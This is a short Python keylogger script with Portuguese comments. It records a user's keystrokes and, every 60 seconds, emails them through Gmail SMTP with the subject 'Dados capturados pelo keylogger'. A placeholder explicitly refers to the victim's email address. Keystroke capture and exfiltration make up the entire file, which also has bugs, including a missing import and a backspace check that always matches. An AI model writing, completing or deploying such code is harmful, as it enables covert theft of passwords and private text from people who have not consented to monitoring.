teclas_teste = ["a", "b", "ENTER"]
print("Eventos simulados:", " ".join(teclas_teste))
import smtplib
from email.mime.text import MIMEText
from threading import Timer
from dotenv import load_dotenv
import os
load_dotenv("senha.env")

log = ""



# CONFIGURAÇÕES D/ E-MAIL
EMAIL_ORIGEM = "USE O email da vitima @ provedor.com"
EMAIL_DESTINO = "USE O EMAIL DE DESTINO @ provedor.com"
SENHA_EMAIL = os.getenv("SENHA_EMAIL")

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    #Agender o envio a cada 60 segundos
    Timer(60, enviar_email).start()





def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass #Ignora o control, shift, etc...

#Inicia o Keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()